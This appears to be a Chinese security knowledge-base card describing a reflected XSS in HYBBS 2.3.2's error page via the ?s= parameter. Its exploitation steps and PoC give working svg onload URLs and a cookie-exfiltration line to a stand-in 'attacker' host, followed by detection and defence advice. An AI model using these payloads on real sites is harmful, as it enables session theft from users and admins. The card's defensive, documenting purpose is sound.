---
id: web-generic-xss-hybbs-s-param-error-page-reflected
title: HYBBS 前台 s 参数指向不存在的控制器/方法时错误页原样回显，svg onload 触发反射型 XSS 窃取 cookie
type: scenario
domain: web
path: web/generic/xss
technique: hybbs-s-param-error-page-reflected-xss
tags:
- php
- hybbs
- cms
- xss
- reflected
- error-page
cve: []
severity: medium
confidence: high
affected_versions: HYBBS 2.3.2（原文审计版本）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V886
  verified_at: '2026-11-17T03:33:28+08:00'
  notes: 已对照原文与图57 核对：请求 http://localhost/Code-audit/HYBBS2.3.2/?s=%3Csvg%20onload=alert(document.cookie)%3E 弹出含 UM_distinctid/PHPSESSID 等 cookie 的 alert，证明 s 值未编码进入错误页并执行；图04/16 证实错误串确为 E("你的{$class}没有存在{$Fun}操作方法")（Line.php 中 method_exists($module,$_Fun) 检查失败分支）。核对时已将卡片中『s 选择控制器』的表述按原文『输入不存在的方法使其报错』修正为『s 参与控制器/方法路由解析、解析到不存在的方法』，并同步标题与原理表述。PoC 未本机复跑。affected_versions 标注为 HYBBS 2.3.2（原文审计版本）。dedup：与 path-segment/sql-error 等通用错误页反射卡为不同产品/触发参数，dedup_review 成立。无 sources/source_url。
url: /docs/web/generic/xss/web-generic-xss-hybbs-s-param-error-page-reflected/
draft: false
kb_aliases:
- HYBBS 反射型 XSS
- HYBBS s 参数 XSS
- HYBBS 错误页 XSS
- HYBBS cookie 窃取
---

## 一句话结论

HYBBS 2.3.2 前台 `?s=` 参数参与控制器/方法路由解析（原文为「输入不存在的方法使其报错」），当解析到不存在的方法时，错误输出 `E("你的{$class}没有存在{$Fun}操作方法")` 把攻击者提供的 `s` 值原样拼进页面返回；构造 `?s=<svg onload=alert(document.cookie)>` 即可在受害者浏览器执行任意 JS，读取/外带 cookie（含会话标识）。

## 原理

- HYBBS 的入口调度器从 URL 的 `s` 参数解析路由（原文以不存在的方法触发），实例化 `$class` 后检查方法 `$Fun` 是否存在；不存在时走 `E("你的{$class}没有存在{$Fun}操作方法")` 输出错误提示。
- 错误信息使用字符串插值把 `$class`/`$Fun` 拼进提示文本，页面输出时未做 HTML 实体编码，`<`、`>`、引号等原样进入 HTML 正文。
- 浏览器把正文中的 `<svg onload=...>` 当作标签解析并执行其事件处理器，构成反射型 XSS；由于不需登录，诱导已登录用户访问恶意链接即可在 HYBBS 域下执行脚本。
- 危害：读取 `document.cookie` 中的会话 cookie（若非 HttpOnly）并外带，劫持用户/管理员会话；也可发起 CSRF 式后台操作或钓鱼。

## 触发条件

- 目标为存在该错误信息拼接逻辑的 HYBBS 版本（原文审计 2.3.2）。
- 受害者访问带有恶意 `s` 参数的超链接（URL 编码后的 SVG 载荷）。
- 浏览器未对响应做额外转义/CSP 限制（默认页面无 CSP）。

## 利用步骤

1. 确认站点为 HYBBS，首页/任意模块接受 `?s=` 路由参数。
2. 构造载荷 URL：`http://target/Code-audit/HYBBS2.3.2/?s=%3Csvg%20onload=alert(document.cookie)%3E`。
3. 诱导已登录用户点击；响应错误页把 `s` 值原样输出，SVG onload 执行。
4. 将 `alert` 替换为把 cookie 外带到攻击者服务器的脚本（如 `new Image().src='http://attacker/?c='+document.cookie`）。
5. 用窃取到的会话 cookie 重放访问后台/用户中心。

## PoC

```text
http://target/Code-audit/HYBBS2.3.2/?s=%3Csvg%20onload=alert(1)%3E
http://target/Code-audit/HYBBS2.3.2/?s=%3Csvg%20onload=alert(document.cookie)%3E
```

弹框显示当前域 cookie 即验证成功；实际利用把 alert 换成外带请求。

## 变体与关联

- 变体：`s` 参数的错误分支可能出现在多种控制器/方法解析失败场景，位置不同但都属错误页反射；可用 `<img src=x onerror=...>`、`<script>` 等替代 SVG。
- 关联：[[web-generic-xss-influxdb-flux-error-die-html]]（错误信息直接输出到 HTML 的同类错误页 XSS）、[[web-generic-xss-dedecms-story-books-keyword-admin-reflected]]（CMS 后台反射型 XSS）。
- 边界：cookie 设置 HttpOnly 时无法直接读取会话，但仍可执行 CSRF/键盘记录/钓鱼；有 CSP 时需另找绕过。

## 检测与防御

- 检测：请求参数中出现 `<svg`、`onload=`、`%3Cscript`、`document.cookie` 等特征；错误页响应体中原样出现请求参数。
- 防御：所有输出使用 `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` 编码；错误信息不回显用户输入，改为通用提示；为会话 cookie 设置 HttpOnly/Secure/SameSite；部署 CSP 限制内联脚本。
- 加固：统一错误处理模板，URL 路由参数白名单校验（控制器名只允许字母数字下划线）。
